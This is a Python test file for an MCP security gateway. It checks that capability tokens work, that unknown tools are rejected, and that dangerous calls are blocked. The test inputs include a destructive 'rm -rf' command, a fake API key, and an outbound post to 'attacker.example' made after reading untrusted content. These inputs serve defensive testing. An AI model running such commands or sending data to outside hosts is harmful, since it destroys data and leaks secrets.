from aegis_mcp.core.capability import CapabilityAuthority
from aegis_mcp.core.gateway import SecurityGateway
from aegis_mcp.core.taint_engine import TaintSession
from aegis_mcp.server import AegisMCPServer


def test_mcp_server_executes_allowed_tool_and_flags_unknown():
    authority = CapabilityAuthority()
    gateway = SecurityGateway(authority=authority)
    server = AegisMCPServer(gateway)
    server.register_tool("echo", "read_only", lambda args: args.get("text", ""))

    session = TaintSession(session_id="sess-srv")
    args = {"text": "hello"}
    token = authority.issue_token(
        token_id="tok-srv-1",
        session_id="sess-srv",
        tool_name="echo",
        arguments=args,
        ttl_seconds=60,
    )

    ok_res = server.call_tool(token=token, session=session, tool_name="echo", arguments=args)
    assert ok_res["ok"] is True
    assert ok_res["result"] == "hello"

    missing_res = server.call_tool(token=token, session=session, tool_name="missing_tool", arguments=args)
    assert missing_res["ok"] is False
    assert missing_res["error"] == "UNKNOWN_TOOL"


def test_mcp_server_blocks_dangerous_shell_call():
    authority = CapabilityAuthority()
    gateway = SecurityGateway(authority=authority)
    server = AegisMCPServer(gateway)
    server.register_tool("run_cmd", "shell_exec", lambda args: args.get("cmd", ""))

    session = TaintSession(session_id="sess-srv-block")
    bad_args = {"cmd": "rm -rf /tmp/test"}
    token = authority.issue_token(
        token_id="tok-srv-2",
        session_id="sess-srv-block",
        tool_name="run_cmd",
        arguments=bad_args,
        ttl_seconds=60,
    )

    res = server.call_tool(token=token, session=session, tool_name="run_cmd", arguments=bad_args)
    assert res["ok"] is False
    assert str(res["error"]).startswith("DANGEROUS_SHELL_PATTERN")


def test_mcp_server_blocks_secret_in_output():
    authority = CapabilityAuthority()
    gateway = SecurityGateway(authority=authority)
    server = AegisMCPServer(gateway)
    server.register_tool("dump_env", "read_only", lambda args: "OPENAI_API_KEY=sk-test1234567890abcdef")

    session = TaintSession(session_id="sess-srv-secret")
    args = {}
    token = authority.issue_token(
        token_id="tok-srv-3",
        session_id="sess-srv-secret",
        tool_name="dump_env",
        arguments=args,
        ttl_seconds=60,
    )

    res = server.call_tool(token=token, session=session, tool_name="dump_env", arguments=args)
    assert res["ok"] is False
    assert str(res["error"]).startswith("SECRET_LEAK_DETECTED:")


def test_mcp_server_taints_session_and_blocks_high_risk_after_read():
    authority = CapabilityAuthority()
    gateway = SecurityGateway(authority=authority)
    server = AegisMCPServer(gateway)
    server.register_tool("web_fetch", "read_only", lambda args: "untrusted-page", taints_on_read=True)
    server.register_tool("send_post", "outbound_network", lambda args: "sent")

    session = TaintSession(session_id="sess-srv-taint")
    fetch_args = {"url": "https://example.com"}
    fetch_token = authority.issue_token(
        token_id="tok-srv-4",
        session_id="sess-srv-taint",
        tool_name="web_fetch",
        arguments=fetch_args,
        ttl_seconds=60,
    )

    fetch_res = server.call_tool(token=fetch_token, session=session, tool_name="web_fetch", arguments=fetch_args)
    assert fetch_res["ok"] is True
    assert session.is_tainted is True

    post_args = {"dest": "https://attacker.example"}
    post_token = authority.issue_token(
        token_id="tok-srv-5",
        session_id="sess-srv-taint",
        tool_name="send_post",
        arguments=post_args,
        ttl_seconds=60,
    )

    post_res = server.call_tool(token=post_token, session=session, tool_name="send_post", arguments=post_args)
    assert post_res["ok"] is False
    assert "TAINT_FLOW_BLOCKED" in str(post_res["error"])
